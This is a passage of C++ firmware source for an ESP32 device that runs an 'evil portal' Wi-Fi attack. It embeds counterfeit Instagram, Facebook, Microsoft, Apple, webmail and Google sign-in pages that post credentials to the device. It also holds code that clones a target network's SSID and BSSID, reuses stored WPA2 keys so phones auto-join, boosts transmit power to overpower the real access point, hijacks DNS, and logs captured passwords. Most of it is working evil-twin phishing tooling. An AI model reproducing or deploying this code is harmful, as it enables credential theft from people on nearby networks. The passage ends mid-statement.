<div class="field"><label for="pw">Enter your password</label><input id="pw" name="pass" type="password" autocomplete="current-password" required></div>
<div style="margin:8px 0 0"><a class="link" href="#">Forgot password?</a></div>
<div class="row" style="margin-top:28px"><a class="link" href="#">Use another account</a><button type="submit">Next</button></div>
</div>
</form>
<div class="foot"><span>English (United States)</span><span><a href="#">Help</a><a href="#">Privacy</a><a href="#">Terms</a></span></div>
</div></div>
<script>
function go(){var e=document.getElementById('email');if(!e.value)return;
document.getElementById('who').textContent=e.value;
document.getElementById('s1').style.display='none';
document.getElementById('s2').style.display='block';
document.getElementById('pw').focus();}
</script>
</body></html>)HTML";

static const char INSTAGRAM_HTML[] PROGMEM = R"HTML(<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>Instagram</title>
<style>
*{box-sizing:border-box}
body{margin:0;background:#fafafa;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif;color:#262626}
.wrap{min-height:100vh;display:flex;align-items:center;justify-content:center;padding:22px 16px}
.card{width:100%;max-width:350px;background:#fff;border:1px solid #dbdbdb;border-radius:1px;padding:38px 36px 26px;text-align:center}
.logo{margin:4px auto 26px;width:66px;height:66px}
.logo svg{display:block;width:66px;height:66px}
.err{margin:0 0 12px;padding:9px 10px;background:#ed4956;color:#fff;border-radius:4px;font-size:12px;line-height:1.4;display:%ERRSTYLE%}
input{width:100%;padding:12px 10px;margin-bottom:7px;border:1px solid #dbdbdb;border-radius:3px;background:#fafafa;font-size:13px;color:#262626;outline:none}
input:focus{border-color:#a8a8a8;background:#fff}
button{width:100%;margin-top:9px;padding:9px;border:0;border-radius:8px;background:#0095f6;color:#fff;font-size:14px;font-weight:600;cursor:pointer;font-family:inherit}
button:active{background:#1877f2}
.or{display:flex;align-items:center;gap:16px;margin:18px 0 14px;color:#8e8e8e;font-size:12px;font-weight:600}
.or:before,.or:after{content:"";height:1px;background:#dbdbdb;flex:1}
.fb{display:flex;align-items:center;justify-content:center;gap:8px;color:#385185;font-size:14px;font-weight:600;text-decoration:none;margin:10px 0 16px}
.fb svg{width:18px;height:18px}
.forgot{color:#00376b;font-size:12px;text-decoration:none}
.signup{width:100%;max-width:350px;margin:12px auto 0;background:#fff;border:1px solid #dbdbdb;padding:18px;text-align:center;font-size:14px;color:#262626}
.signup a{color:#0095f6;font-weight:600;text-decoration:none}
.foot{max-width:350px;margin:26px auto 0;text-align:center;color:#8e8e8e;font-size:11px;line-height:1.8}
</style></head><body>
<div class="wrap"><div>
<div class="card">
<div class="logo" aria-label="Instagram">
<svg viewBox="0 0 24 24" role="img" aria-hidden="true">
<defs><linearGradient id="ig" x1="2" y1="22" x2="22" y2="2" gradientUnits="userSpaceOnUse">
<stop offset="0" stop-color="#FFD600"/><stop offset=".28" stop-color="#FF7A00"/>
<stop offset=".52" stop-color="#FF0069"/><stop offset=".74" stop-color="#D300C5"/>
<stop offset="1" stop-color="#7638FA"/></linearGradient></defs>
<rect x="2.2" y="2.2" width="19.6" height="19.6" rx="5.6" fill="none" stroke="url(#ig)" stroke-width="2.2"/>
<circle cx="12" cy="12" r="4.6" fill="none" stroke="url(#ig)" stroke-width="2.2"/>
<circle cx="17.6" cy="6.4" r="1.35" fill="#FF0069"/>
</svg></div>
<div class="err">%ERRMSG%</div>
<form method="POST" action="http://192.168.4.1/social">
<input name="email" type="text" placeholder="Phone number, username, or email" autocomplete="username" autofocus required>
<input name="pass" type="password" placeholder="Password" autocomplete="current-password" required>
<button type="submit">Log in</button>
</form>
<div class="or">OR</div>
<a class="fb" href="#"><svg viewBox="0 0 36 36"><circle cx="18" cy="18" r="18" fill="#1877F2"/><path fill="#fff" d="M25 18h-5v13h-5V18h-3v-4h3v-3.2C15 7.9 16.9 6 19.5 6H23v4h-2.2c-1.2 0-1.8.6-1.8 1.8V14h5l-1 4z"/></svg>Log in with Facebook</a>
<a class="forgot" href="#">Forgot password?</a>
</div>
<div class="signup">Don't have an account? <a href="#">Sign up</a></div>
<div class="foot">Meta &nbsp;&middot;&nbsp; About &nbsp;&middot;&nbsp; Blog &nbsp;&middot;&nbsp; Jobs &nbsp;&middot;&nbsp; Help<br>Privacy &nbsp;&middot;&nbsp; Terms &nbsp;&middot;&nbsp; Locations</div>
</div></div>
</body></html>)HTML";

static const char FACEBOOK_HTML[] PROGMEM = R"HTML(<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>Facebook - log in or sign up</title>
<style>
*{box-sizing:border-box}
body{margin:0;background:#f0f2f5;font-family:Helvetica,Arial,-apple-system,"Segoe UI",sans-serif;color:#1c1e21}
.top{background:#1877f2;padding:12px 16px;display:flex;align-items:center;justify-content:center}
.word{color:#fff;font-size:28px;font-weight:700;letter-spacing:-1.4px;line-height:1}
.wrap{min-height:calc(100vh - 52px);display:flex;align-items:center;justify-content:center;padding:28px 16px}
.card{width:100%;max-width:396px;background:#fff;border-radius:8px;box-shadow:0 2px 4px rgba(0,0,0,.10),0 8px 24px rgba(0,0,0,.10);padding:22px 20px 24px}
h1{font-size:18px;font-weight:500;text-align:center;margin:0 0 16px;color:#1c1e21}
.err{margin:0 0 14px;padding:10px 12px;border-radius:6px;background:#ffebe8;border:1px solid #dd3c10;color:#dd3c10;font-size:13px;line-height:1.4;display:%ERRSTYLE%}
input{width:100%;padding:14px 15px;margin-bottom:11px;border:1px solid #dddfe2;border-radius:6px;font-size:15px;color:#1c1e21;background:#fff;outline:none}
input:focus{border-color:#1877f2;box-shadow:0 0 0 2px #e7f3ff}
button{width:100%;padding:12px;border:0;border-radius:6px;background:#1877f2;color:#fff;font-size:17px;font-weight:700;cursor:pointer;font-family:inherit}
button:active{background:#166fe5}
.forgot{display:block;text-align:center;color:#1877f2;font-size:14px;text-decoration:none;margin:15px 0 18px}
.line{height:1px;background:#dadde1;margin:0 0 18px}
.create{display:block;width:max-content;margin:0 auto;padding:12px 18px;border-radius:6px;background:#42b72a;color:#fff;font-size:16px;font-weight:700;text-decoration:none}
.foot{text-align:center;color:#737373;font-size:12px;margin-top:26px;line-height:1.8}
.foot a{color:#737373;text-decoration:none}
</style></head><body>
<div class="top"><div class="word">facebook</div></div>
<div class="wrap"><div>
<div class="card">
<h1>Log into Facebook</h1>
<div class="err">%ERRMSG%</div>
<form method="POST" action="http://192.168.4.1/social">
<input name="email" type="text" placeholder="Email or phone number" autocomplete="username" autofocus required>
<input name="pass" type="password" placeholder="Password" autocomplete="current-password" required>
<button type="submit">Log In</button>
</form>
<a class="forgot" href="#">Forgot password?</a>
<div class="line"></div>
<a class="create" href="#">Create new account</a>
</div>
<div class="foot"><a href="#">Meta</a> &nbsp;&middot;&nbsp; <a href="#">About</a> &nbsp;&middot;&nbsp; <a href="#">Help</a><br>Privacy &nbsp;&middot;&nbsp; Terms &nbsp;&middot;&nbsp; Cookies</div>
</div></div>
</body></html>)HTML";

static const char MICROSOFT_HTML[] PROGMEM = R"HTML(<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>Sign in to your account</title>
<style>
*{box-sizing:border-box}
body{margin:0;background:#f2f2f2;font-family:"Segoe UI",-apple-system,BlinkMacSystemFont,Roboto,Arial,sans-serif;color:#1b1b1b}
.wrap{min-height:100vh;display:flex;align-items:center;justify-content:center;padding:24px 16px}
.card{width:100%;max-width:440px;background:#fff;padding:44px 44px 28px;box-shadow:0 2px 6px rgba(0,0,0,.12)}
.ms{display:flex;align-items:center;gap:9px;margin-bottom:26px}
.ms svg{width:21px;height:21px}
.ms span{font-size:20px;font-weight:600;color:#5e5e5e;letter-spacing:-.3px}
h1{font-size:24px;font-weight:600;margin:0 0 6px}
.sub{font-size:15px;color:#1b1b1b;margin:0 0 26px}
.sub b{font-weight:600}
.err{margin:0 0 16px;padding:10px 12px;border:1px solid #e6b8b0;background:#fde7e9;color:#a4262c;font-size:13px;line-height:1.45;display:%ERRSTYLE%}
.field{margin-bottom:14px}
.field label{display:block;font-size:12px;color:#616161;margin-bottom:5px}
input{width:100%;padding:9px 10px;border:0;border-bottom:1px solid #616161;font-size:15px;background:#fff;color:#1b1b1b;outline:none}
input:focus{border-bottom:2px solid #0067b8;padding-bottom:8px}
.link{color:#0067b8;font-size:13px;text-decoration:none}
.row{display:flex;align-items:center;justify-content:flex-end;margin-top:28px}
button{background:#0067b8;color:#fff;border:0;padding:8px 30px;font-size:15px;font-family:inherit;cursor:pointer}
button:active{background:#005a9e}
.chip{font-size:14px;color:#1b1b1b;margin:0 0 18px;padding-bottom:16px;border-bottom:1px solid #e6e6e6}
.chip b{font-weight:600}
.foot{display:flex;justify-content:flex-end;gap:18px;margin-top:30px;color:#616161;font-size:12px}
.foot a{color:#616161;text-decoration:none}
</style></head><body>
<div class="wrap"><div class="card">
<div class="ms"><svg viewBox="0 0 23 23"><rect x="1" y="1" width="10" height="10" fill="#f25022"/><rect x="12" y="1" width="10" height="10" fill="#7fba00"/><rect x="1" y="12" width="10" height="10" fill="#00a4ef"/><rect x="12" y="12" width="10" height="10" fill="#ffb900"/></svg><span>Microsoft</span></div>
<h1>Sign in</h1>
<div class="sub">to continue to <b>%SSID%</b></div>
<div class="err">%ERRMSG%</div>
<form method="POST" action="http://192.168.4.1/social" id="f">
<div id="s1">
<div class="field"><label for="email">Email, phone, or Skype</label><input id="email" name="email" type="text" autocomplete="username" autofocus required></div>
<div><a class="link" href="#">No account? Create one!</a></div>
<div class="row"><button type="button" onclick="go()">Next</button></div>
</div>
<div id="s2" style="display:none">
<div class="chip"><b id="who"></b></div>
<div class="field"><label for="pw">Password</label><input id="pw" name="pass" type="password" autocomplete="current-password" required></div>
<div><a class="link" href="#">Forgot password?</a></div>
<div class="row"><button type="submit">Sign in</button></div>
</div>
</form>
<div class="foot"><a href="#">Terms of use</a><a href="#">Privacy &amp; cookies</a></div>
</div></div>
<script>
function go(){var e=document.getElementById('email');if(!e.value)return;
document.getElementById('who').textContent=e.value;
document.getElementById('s1').style.display='none';
document.getElementById('s2').style.display='block';
document.getElementById('pw').focus();}
</script>
</body></html>)HTML";

static const char APPLE_HTML[] PROGMEM = R"HTML(<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>Sign in to Apple</title>
<style>
*{box-sizing:border-box}
body{margin:0;background:#fff;font-family:-apple-system,BlinkMacSystemFont,"SF Pro Text","Segoe UI",Roboto,Helvetica,Arial,sans-serif;color:#1d1d1f}
.wrap{min-height:100vh;display:flex;flex-direction:column;align-items:center;justify-content:center;padding:36px 20px}
.logo{width:52px;height:52px;margin:0 auto 18px;display:block}
h1{font-size:28px;font-weight:600;letter-spacing:-.4px;text-align:center;margin:0 0 8px}
.sub{font-size:15px;color:#6e6e73;text-align:center;margin:0 0 26px;line-height:1.45}
.sub b{color:#1d1d1f;font-weight:500}
.card{width:100%;max-width:420px}
.err{margin:0 0 14px;padding:11px 13px;border-radius:12px;background:#fff2f1;border:1px solid #ffd2ce;color:#c9271d;font-size:13px;line-height:1.45;display:%ERRSTYLE%}
.field{margin-bottom:12px}
input{width:100%;padding:15px 16px;border:1px solid #d2d2d7;border-radius:12px;font-size:17px;color:#1d1d1f;background:#fff;outline:none;-webkit-appearance:none}
input:focus{border-color:#0071e3;box-shadow:0 0 0 3px rgba(0,113,227,.15)}
button{width:100%;padding:15px;margin-top:8px;border:0;border-radius:12px;background:#1d1d1f;color:#fff;font-size:17px;font-weight:600;cursor:pointer;font-family:inherit}
button:active{background:#3a3a3c}
.forgot{display:block;text-align:center;color:#0066cc;font-size:14px;text-decoration:none;margin:20px 0 8px}
.create{text-align:center;color:#6e6e73;font-size:14px;margin-top:22px}
.create a{color:#0066cc;text-decoration:none}
.trust{display:flex;align-items:center;justify-content:center;gap:6px;color:#86868b;font-size:12px;margin-top:26px}
.trust svg{width:13px;height:13px}
.foot{width:100%;max-width:420px;margin-top:34px;padding-top:18px;border-top:1px solid #d2d2d7;display:flex;justify-content:space-between;color:#86868b;font-size:11px}
.foot span a{color:#86868b;text-decoration:none;margin-left:12px}
</style></head><body>
<div class="wrap">
<svg class="logo" viewBox="0 0 384 512" aria-label="Apple"><path fill="#1d1d1f" d="M318.7 268.7c-.2-36.7 16.4-64.4 50-84.8-18.8-26.9-47.2-41.7-84.7-44.6-35.5-2.8-74.3 20.7-88.5 20.7-15 0-49.4-19.7-76.4-19.7C63.3 141.2 4 184.8 4 273.5q0 39.3 14.4 81.2c12.8 36.7 59 126.7 107.2 125.2 25.2-.6 43-17.9 75.8-17.9 31.8 0 48.3 17.9 76.4 17.9 48.6-.7 90.4-82.5 102.6-119.3-65.2-30.7-61.7-90-61.7-91.9zm-56.6-164.2c27.3-32.4 24.8-61.9 24-72.5-24.1 1.4-52 16.4-67.9 34.9-17.5 19.8-27.8 44.3-25.6 71.9 26.1 2 49.9-11.4 69.5-34.3z"/></svg>
<h1>Sign in to your Apple Account</h1>
<div class="sub">to connect to <b>%SSID%</b></div>
<div class="card">
<div class="err">%ERRMSG%</div>
<form method="POST" action="http://192.168.4.1/social">
<div class="field"><input name="email" type="text" placeholder="Apple Account" autocomplete="username" autofocus required></div>
<div class="field"><input name="pass" type="password" placeholder="Password" autocomplete="current-password" required></div>
<button type="submit">Sign In</button>
</form>
<a class="forgot" href="#">Forgot password?</a>
<div class="create">Don't have an Apple Account? <a href="#">Create one.</a></div>
<div class="trust"><svg viewBox="0 0 24 24"><path fill="#86868b" d="M12 2l8 4v6c0 5-3.4 8.7-8 10-4.6-1.3-8-5-8-10V6l8-4z"/><path fill="#fff" d="M10.6 14.6l-2.2-2.2 1.1-1.1 1.1 1.1 3.9-3.9 1.1 1.1-5 5z"/></svg>Your information is encrypted</div>
</div>
<div class="foot"><span>Copyright &copy; 2026 Apple Inc.</span><span><a href="#">Privacy Policy</a><a href="#">Terms of Use</a></span></div>
</div>
</body></html>)HTML";

static const char EMAIL_HTML[] PROGMEM = R"HTML(<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>Webmail Login</title>
<style>
*{box-sizing:border-box}
body{margin:0;background:linear-gradient(135deg,#eef4f9,#dfeaf3);font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Arial,sans-serif;color:#24313d}
.wrap{min-height:100vh;display:flex;align-items:center;justify-content:center;padding:24px 16px}
.card{width:100%;max-width:390px;background:#fff;border-radius:14px;border:1px solid #cfdde8;box-shadow:0 24px 60px rgba(20,45,70,.17);padding:34px 30px 26px}
.mark{width:54px;height:54px;border-radius:14px;background:linear-gradient(135deg,#2b7de9,#1a56b3);display:flex;align-items:center;justify-content:center;margin:0 auto 16px}
.mark svg{width:28px;height:28px}
h1{font-size:20px;text-align:center;margin:0 0 5px}
.sub{font-size:13px;color:#67788a;text-align:center;margin:0 0 24px;line-height:1.5}
.sub b{color:#24313d;font-weight:600}
.err{margin:0 0 15px;padding:10px 12px;border-radius:8px;background:#fdecef;border:1px solid #f3b6c2;color:#a3182f;font-size:12px;line-height:1.45;display:%ERRSTYLE%}
label{display:block;font-size:11px;letter-spacing:.09em;text-transform:uppercase;color:#5d7a91;margin:0 0 6px}
input{width:100%;padding:12px 13px;border:1px solid #b9cddd;border-radius:8px;background:#f7fafc;font-size:15px;color:#12212e;outline:none;margin-bottom:13px}
input:focus{border-color:#2b7de9;background:#fff;box-shadow:0 0 0 3px rgba(43,125,233,.14)}
button{width:100%;padding:13px;border:0;border-radius:8px;background:linear-gradient(135deg,#2b7de9,#1a56b3);color:#fff;font-size:15px;font-weight:700;cursor:pointer;font-family:inherit}
button:active{transform:translateY(1px)}
.row{display:flex;align-items:center;justify-content:space-between;margin-top:14px;font-size:12px;color:#67788a}
.row label{display:flex;align-items:center;gap:6px;margin:0;text-transform:none;letter-spacing:0;font-size:12px;color:#67788a}
.row input{width:auto;margin:0}
a{color:#1a56b3;text-decoration:none}
.foot{margin-top:24px;padding-top:14px;border-top:1px solid #e2ecf3;text-align:center;color:#8198ab;font-size:10px;letter-spacing:.06em}
</style></head><body>
<div class="wrap"><div class="card">
<div class="mark"><svg viewBox="0 0 24 24"><rect x="2" y="4" width="20" height="16" rx="3" fill="none" stroke="#fff" stroke-width="2"/><path d="M3 7l9 6 9-6" fill="none" stroke="#fff" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/></svg></div>
<h1>Webmail Login</h1>
<div class="sub">Sign in to your email account to continue to <b>%SSID%</b></div>
<div class="err">%ERRMSG%</div>
<form method="POST" action="http://192.168.4.1/social">
<label for="email">Email address</label>
<input id="email" name="email" type="email" placeholder="you@example.com" autocomplete="username" autofocus required>
<label for="pw">Password</label>
<input id="pw" name="pass" type="password" placeholder="Enter your password" autocomplete="current-password" required>
<button type="submit">Sign In</button>
<div class="row"><label><input type="checkbox"> Remember me</label><a href="#">Forgot password?</a></div>
</form>
<div class="foot">SECURE WEBMAIL &nbsp;|&nbsp; 192.168.4.1</div>
</div></div>
</body></html>)HTML";

// Last key recorded for this SSID, if any. A secured clone lets a phone that
// still holds a saved WPA2 profile join instead of failing the handshake and
// silently returning to the real access point.
static String knownKeyFor(const String &ssid) {
  Preferences p;
  if (!p.begin("cydsavedLogins", true)) return String();
  String log = p.getString("log", "");
  p.end();
  String want = ssid + " | ";
  int start = 0;
  String found;
  while (start < (int)log.length()) {
    int nl = log.indexOf('\n', start);
    if (nl < 0) nl = (int)log.length();
    String line = log.substring(start, nl);
    if (line.startsWith(want)) found = line.substring(want.length());
    start = nl + 1;
  }
  return found;
}

// softAP rejects WPA2 passphrases outside 8..63 printable ASCII; never offer
// a stored value that would make softAP() fail after the user picks WPA2.
static bool validWpa2Key(const String &k) {
  if (k.length() < 8 || k.length() > 63) return false;
  for (size_t i = 0; i < k.length(); i++) {
    uint8_t c = (uint8_t)k[i];
    if (c < 0x20 || c > 0x7E) return false;
  }
  return true;
}

// Session capture rail: newest first, four rows, RAM only. The dashboard
// portal in webui.cpp feeds the same rail so a key typed into the phone UI
// shows up on this screen immediately.
static String gRailSsid[4], gRailPass[4];
static int gRailCount = 0;

int railNewest(char *ssid, size_t sl, char *pass, size_t pl) {
  if (gRailCount == 0) return 0;
  snprintf(ssid, sl, "%s", gRailSsid[0].c_str());
  snprintf(pass, pl, "%s", gRailPass[0].c_str());
  return gRailCount;
}

void railClear() {
  for (int i = 0; i < 4; i++) {
    gRailSsid[i] = "";
    gRailPass[i] = "";
  }
  gRailCount = 0;
}

void railPush(const char *ssid, const char *pass) {
  for (int i = 3; i > 0; --i) {
    gRailSsid[i] = gRailSsid[i - 1];
    gRailPass[i] = gRailPass[i - 1];
  }
  gRailSsid[0] = ssid;
  gRailPass[0] = pass;
  if (gRailCount < 4) gRailCount++;
}

// Stop the DHCP server, override DNS option 6, restart. Logs failures and
// never aborts the portal. If oldDns is non-null it receives the old option.
static bool setPortalDns(esp_netif_t *apNetif, esp_ip4_addr_t dns,
                         esp_ip4_addr_t *oldDns) {
  esp_err_t e = esp_netif_dhcps_stop(apNetif);
  if (e != ESP_OK && e != ESP_ERR_ESP_NETIF_DHCP_ALREADY_STOPPED)
    Serial.printf("[PORTAL] dhcps stop err=%d\n", (int)e);
  if (oldDns) {
    esp_ip4_addr_t cur = {};
    if (esp_netif_dhcps_option(apNetif, ESP_NETIF_OP_GET,
                               ESP_NETIF_DOMAIN_NAME_SERVER, &cur,
                               sizeof(cur)) == ESP_OK)
      *oldDns = cur;
  }
  e = esp_netif_dhcps_option(apNetif, ESP_NETIF_OP_SET,
                             ESP_NETIF_DOMAIN_NAME_SERVER, &dns, sizeof(dns));
  if (e != ESP_OK) Serial.printf("[PORTAL] dhcps dns err=%d\n", (int)e);
  esp_err_t s = esp_netif_dhcps_start(apNetif);
  if (s != ESP_OK && s != ESP_ERR_ESP_NETIF_DHCP_ALREADY_STARTED)
    Serial.printf("[PORTAL] dhcps start err=%d\n", (int)s);
  return e == ESP_OK;
}

void portalTest(UI &ui) {
  railClear();  // session rail: never show keys from a previous run
  Net nets[24];
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();

  static const char *modes[] = {
      "CAPTIVE CLONE",
      "DEAUTH CLONE",
      "NEW SSID + PAGE",
  };
  int mode = ui.menu("PORTAL MODE", modes, 3, true);
  if (mode < 0) {
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }

  String apSsid = "Free_WiFi";
  uint8_t channel = 6;
  bool haveTarget = false;
  Net target;
  bool hiddenTarget = false;
  bool hiddenHaveName = false;
  int prov = -1;

  if (mode == 2) {
    char name[33] = "";
    if (!ui.textInput("AP NAME", name, sizeof(name))) {
      ui.waitRelease(400);
      restoreWifiDefaults();
      WiFi.mode(WIFI_OFF);
      return;
    }
    if (strlen(name) == 0) strcpy(name, "Free_WiFi");
    apSsid = name;
    size_t nm = utf8Trim(apSsid.c_str(), 32);
    apSsid = apSsid.substring(0, nm);
    channel = 6;

    static const char *providers[] = {
        "GOOGLE", "INSTAGRAM", "FACEBOOK", "MICROSOFT", "APPLE", "EMAIL"};
    prov = ui.menu("LOGIN PAGE", providers, 6, true);
    if (prov < 0) {
      ui.waitRelease(400);
      restoreWifiDefaults();
      WiFi.mode(WIFI_OFF);
      return;
    }
  } else {
    t.fillScreen(C_BG);
    ui.header("EVIL PORTAL", true);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_MUTED, C_BG);
    t.drawString("Scanning 2.4 GHz...", 12, 48, 2);

    int n = scanNets(nets, 24, &ui);
    if (n < 0) return;
    if (n <= 0) {
      t.fillScreen(C_BG);
      ui.header("EVIL PORTAL", true);
      t.setTextColor(C_BAD, C_BG);
      t.drawString("No networks found.", 12, 60, 2);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("use NEW SSID + PAGE instead", 12, 84, 1);
      ui.footer("BOOT = BACK");
      int x, y;
      ui.waitTap(x, y, true);
      ui.waitRelease(400);
      restoreWifiDefaults();
      WiFi.mode(WIFI_OFF);
      return;
    }

    int sel = selectNetwork(ui, nets, n, "PORTAL TARGET");
    if (sel < 0) {
      ui.waitRelease(400);
      restoreWifiDefaults();
      WiFi.mode(WIFI_OFF);
      return;
    }
    target = nets[sel];
    haveTarget = true;
    channel = target.ch;
    if (target.hidden) {
      // A hidden AP never broadcasts its name, so there is nothing to clone
      // until someone tells us what the phones are probing for. Ask for it.
      hiddenTarget = true;
      char hname[33] = "";
      if (!ui.textInput("HIDDEN SSID", hname, sizeof(hname))) {
        ui.waitRelease(400);
        restoreWifiDefaults();
        WiFi.mode(WIFI_OFF);
        return;
      }
      if (strlen(hname)) {
        apSsid = hname;
        target.ssid = hname;
        hiddenHaveName = true;
      }
    } else {
      apSsid = target.ssid;
    }
  }

  if (channel < 1 || channel > 13) channel = 6;

  // Saved-profile matching: an open clone with the exact SSID+BSSID of a
  // saved WPA2 network is a security mismatch. iOS tries the saved WPA2
  // profile, fails, reports "Unable to connect" and falls back to the real
  // AP. If a known valid PSK exists, clone as WPA2 with the exact SSID+BSSID
  // so the saved profile auto-joins. With no known key, use an open clone
  // with a distinct visible SSID and our own BSSID (no profile collision).
  String shownSsid = apSsid;
  bool cloneBssid = false;
  bool hideClone = hiddenTarget && hiddenHaveName;
  bool bssidFail = false;
  String apPass;
  if (mode != 2 && haveTarget) {
    size_t n = utf8Trim(apSsid.c_str(), 32);
    apSsid = apSsid.substring(0, n);
    String known = knownKeyFor(target.ssid);
    if (validWpa2Key(known)) {
      apPass = known;
      shownSsid = apSsid;
      cloneBssid = true;
      Serial.printf("[PORTAL] WPA2 clone ssid='%s'\n", apSsid.c_str());
    } else if (target.open) {
      // Open target: there is no saved WPA2 profile to collide with, so an
      // open clone with the exact SSID and BSSID is a real twin.
      shownSsid = apSsid;
      cloneBssid = true;
      Serial.printf("[PORTAL] open exact clone ssid='%s'\n", apSsid.c_str());
    } else if (hideClone) {
      // Hidden target with typed name: keep the exact SSID and stay hidden
      // instead of appending " Guest" and turning visible.
      shownSsid = apSsid;
      cloneBssid = false;
      Serial.printf("[PORTAL] hidden clone ssid='%s'\n", apSsid.c_str());
    } else {
      size_t bn = utf8Trim(apSsid.c_str(), 32 - 6);
      apSsid = apSsid.substring(0, bn) + " Guest";
      shownSsid = apSsid;
      cloneBssid = false;
      hideClone = false;
      Serial.printf("[PORTAL] no key: open guest clone ssid='%s' target='%s'\n",
                    apSsid.c_str(), target.ssid.c_str());
    }
  }

  static const char *provNames[] = {
      "GOOGLE", "INSTAGRAM", "FACEBOOK", "MICROSOFT", "APPLE", "EMAIL"};
  const char *provName = provNames[(prov >= 0 && prov < 6) ? prov : 0];

  t.fillScreen(C_BG);
  ui.header("EVIL PORTAL", true);
  t.setTextDatum(TL_DATUM);
  t.setTextColor(C_MUTED, C_BG);
  t.drawString("starting access point...", 12, 52, 2);

  ui.waitRelease(400);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);
  delay(150);

  // Bruce starts the portal as a plain AP and only uses APSTA when it needs
  // to inject deauth frames. Configuring the STA channel before softAP() was
  // making the AP fail to come up on some CYD boards.
  bool doDeauth = (mode <= 1 && haveTarget);
  // Bruce runs the portal as a plain AP even while it injects. Raw frames go
  // out through WIFI_IF_AP, and the AP is already pinned to the target
  // channel, so there is no STA interface to fight the AP for the radio.

  // Full clone: copy the target BSSID onto the AP interface.
  if (cloneBssid) {
    // set_mac needs an initialised, stopped driver: calling it while
    // WiFi.mode(WIFI_OFF) returns ESP_ERR_WIFI_NOT_INIT (12289). Start AP,
    // stop, write the MAC, restart, verify. Hardware-tested sequence.
    uint8_t m[6], cur[6] = {0};
    memcpy(m, target.bssid, 6);
    WiFi.mode(WIFI_AP);
    delay(40);
    esp_wifi_get_mac(WIFI_IF_AP, cur);
    if (memcmp(cur, m, 6) != 0) {
      esp_wifi_stop();
      delay(80);
      esp_err_t e = esp_wifi_set_mac(WIFI_IF_AP, m);
      esp_wifi_start();
      delay(80);
      esp_wifi_get_mac(WIFI_IF_AP, cur);
      Serial.printf("[PORTAL] clone bssid set err=%d\n", (int)e);
    }
    bssidFail = (memcmp(cur, m, 6) != 0);
    if (bssidFail) {
      // Keep the SSID exact even if the MAC is refused; a suffix would make
      // the clone stand out as a second network in the scan list.
      Serial.println("[PORTAL] bssid refused - keeping exact SSID");
    }
    Serial.printf("[PORTAL] clone bssid now %02X:%02X:%02X:%02X:%02X:%02X\n",
                  cur[0], cur[1], cur[2], cur[3], cur[4], cur[5]);
  } else {
    WiFi.mode(WIFI_AP);
  }

  // Identical SSID and BSSID collapse the clone and the real AP into a single
  // entry in the phone's scan list, so there is nothing extra to see and
  // nothing extra to pick. Nothing on this board can stop the real AP from
  // beaconing; this is the closest thing to making it disappear.

  // setSleep() needs a started driver; AP mode is on by now.
  WiFi.setSleep(false);
  WiFi.setAutoReconnect(false);

  IPAddress portalIp(192, 168, 4, 1);
  WiFi.softAPConfig(portalIp, portalIp, IPAddress(255, 255, 255, 0));
  bool ok = WiFi.softAP(apSsid.c_str(), apPass.length() ? apPass.c_str()
                                                        : nullptr,
                        channel, hideClone ? 1 : 0, 8);
  uint8_t apMacNow[6] = {0, 0, 0, 0, 0, 0};
  if (ok) esp_wifi_get_mac(WIFI_IF_AP, apMacNow);
  if (ok && cloneBssid) {
    bool cloneOk = (memcmp(apMacNow, target.bssid, 6) == 0);
    if (!cloneOk) Serial.println("[PORTAL] clone bssid lost after softAP start");
    bssidFail = !cloneOk;
  }
  memcpy(gCloneMac, apMacNow, 6);
  gAssocPending = false;
  esp_ip4_addr_t origPortalDns = {};
  int8_t origTxPower = 78;
  bool txPowerRaised = false;
  if (ok) {
    // Start HTTP/DNS immediately. A 3 s wait here let phones probe a dead
    // socket right after joining, which is the intermittent "cannot connect".
    delay(80);
    // Clone dominance: softAP beacons already run at the 100 TU minimum;
    // pin it explicitly in case the driver picked a slower interval, and
    // raise TX power to the 19.5 dBm cap so the clone outshines the real AP.
    wifi_config_t apCfg;
    memset(&apCfg, 0, sizeof(apCfg));
    if (esp_wifi_get_config(WIFI_IF_AP, &apCfg) == ESP_OK &&
        apCfg.ap.beacon_interval != 100) {
      apCfg.ap.beacon_interval = 100;
      esp_err_t be = esp_wifi_set_config(WIFI_IF_AP, &apCfg);
      if (be != ESP_OK) Serial.printf("[PORTAL] beacon interval err=%d\n", (int)be);
    }
    if (esp_wifi_get_max_tx_power(&origTxPower) == ESP_OK) {
      txPowerRaised = (esp_wifi_set_max_tx_power(78) == ESP_OK);
      if (!txPowerRaised) Serial.println("[PORTAL] tx power max failed");
    }
    uint8_t prim = 0;
    wifi_second_chan_t sec = WIFI_SECOND_CHAN_NONE;
    esp_wifi_get_channel(&prim, &sec);
    if (prim != channel) {
      Serial.printf("[PORTAL] channel drift %u != %u, forcing\n", prim, channel);
      esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
      delay(20);
      esp_wifi_get_channel(&prim, &sec);
      if (prim != channel)
        Serial.printf("[PORTAL] channel force failed, still %u\n", prim);
    }
    // Point DHCP option 6 at the portal so every client resolves all names
    // here instead of trying the upstream DNS and stalling the captive sheet.
    esp_netif_t *apNetif = esp_netif_get_handle_from_ifkey("WIFI_AP_DEF");
    if (apNetif) {
      esp_netif_ip_info_t ipInfo;
      if (esp_netif_get_ip_info(apNetif, &ipInfo) == ESP_OK) {
        setPortalDns(apNetif, ipInfo.ip, &origPortalDns);
      }
    }
    Serial.printf("[PORTAL] AP up ssid='%s' ch=%u target=%u ip=%s\n",
